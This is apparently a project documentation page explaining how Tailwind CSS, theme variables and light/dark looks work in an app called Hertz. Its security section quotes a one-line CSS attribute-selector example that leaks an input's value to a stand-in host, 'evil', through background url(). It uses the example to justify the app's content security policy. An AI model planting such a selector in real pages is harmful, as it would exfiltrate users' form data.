---
title: Tailwind CSS
date: 2026-12-22
tags: [hertz, tech-stack, interface, css]
aliases: [CSS, Theme, Colours, Utility classes]
---

![Tailwind CSS](../assets/banners/tech/tailwind-css.svg)

# Tailwind CSS

[Tailwind CSS](https://tailwindcss.com/) gives small ready-made classes: `p-5` for a space, `flex` for a line. The style is written next to the element, not in a separate file.

## From a class to a pixel

![A class found in the source becomes one rule, which reads a custom property, whose value depends on the look and the theme](../assets/diagrams/tech/tailwind-css.svg)

<details>
<summary>The same path in Mermaid</summary>

```mermaid
flowchart LR
    A["className<br/>bg-surface p-5"] --> B["Tailwind, at build time<br/>scans src/app as text"] --> C["static CSS<br/>.bg-surface { background-color: var(--surface) }"]
    C --> D["theme.css<br/>[data-look] sets --surface"]
    D --> E["light-dark(): #ffffff"]
    D --> F["light-dark(): #211235"]
```

</details>

1. You write `className="bg-surface p-5"`.
2. During the build, Tailwind reads the code and generates only the classes that are used. The browser receives a small, ordinary CSS file.
3. `bg-surface` does not contain a colour. It points to a **variable**, `--surface`.
4. The look and the theme give its value to the variable.

This is how four looks, each one light and dark, work without changing a single component.

## In Hertz

The colours are in `src/app/theme.css`. The first value is for the day, the second for the night:

```css
--surface: light-dark(#ffffff, #211235);
```

To make a fifth look, add a block to this file and its name to the list of the looks.

## More technical

[Tailwind CSS](https://tailwindcss.com/) 3.4 is a compiler that runs as a PostCSS plugin. It scans the source files as plain text, recognises candidates such as `bg-surface` or `md:p-5`, and generates one rule for each. The result is a static file: no style is computed in the browser, and nothing of Tailwind is delivered.

### The code: two levels

Tailwind only knows **names**. From `tailwind.config.ts`:

```ts
// Only names: the values live in src/app/theme.css.
const names = [
  "page", "surface", "raised", "line", "ink", "muted", "sky", "sky-bubble",
  "signal", "signal-strong", "on-signal", "needle", "veil",
];
```

The values are custom properties, resolved by the browser. From `src/app/theme.css`:

```css
--page: light-dark(#f5f0fb, #140922);
--surface: light-dark(#ffffff, #211235);
```

`light-dark()` follows `color-scheme`, which follows the system or the attribute `data-theme`. A look is one block `[data-look="…"]`. The server writes both attributes in the first HTML from two cookies, so there is no flash of the wrong theme. The cookies are compared with a closed list before they are used.

| File | Content |
|---|---|
| `src/app/theme.css` | The values of each look |
| `src/app/globals.css` | The shared parts: `.btn`, `.field`, `.icon-btn`, with `@apply` |
| `src/app/motion.css` | The animations. `prefers-reduced-motion` stops them in `globals.css` |

### CSS and security

CSS is not harmless. An injected style can cover a button (*UI redressing*), or read an attribute and send it: `input[value^="a"] { background: url(https://evil/a) }`.

| Point | State in Hertz |
|---|---|
| Style sheets | `style-src 'self' 'nonce-…'`: only the file of the build, and the styles that carry the nonce |
| Attributes `style="…"` | Allowed by `style-src-attr 'unsafe-inline'`, for the positions of the waves. A single attribute has no selector, so it cannot read another element |
| Exfiltration by `url()` | `img-src`, `font-src` and `connect-src` allow no other origin |
| Colour of a group, chosen by a member | A number from a closed list, checked by the database. Never a CSS value |

A static compiler helps here. A *CSS-in-JS* library would insert styles at run time, and would need the nonce or `'unsafe-inline'`. One dependency still does: see [react-hot-toast](16-small-libraries.md#react-hot-toast).

### Verify

What the compiler generates for one class:

```bash
echo '<p class="bg-surface md:hidden">' > try-classes.html && npx tailwindcss --content try-classes.html -i /dev/stdin <<< '@tailwind utilities;'; rm try-classes.html
```

The policy that is applied to styles:

```bash
curl -skI https://localhost/ | grep -io "style-src[^;]*"
```

### Details that matter

- **A class must appear in full in the source.** The scanner does not evaluate: `"bg-" + name` produces no rule.
- **The order of the file decides** between two rules of the same specificity, not the order in `className`. `!px-3` adds `!important`.
- **A variant is a condition**: `md:` is a media query from 768 px, `hover:` a pseudo-class.

Related: [Headless UI](15-headless-ui.md) · [React](13-react.md) · [Features](../02-features.md)
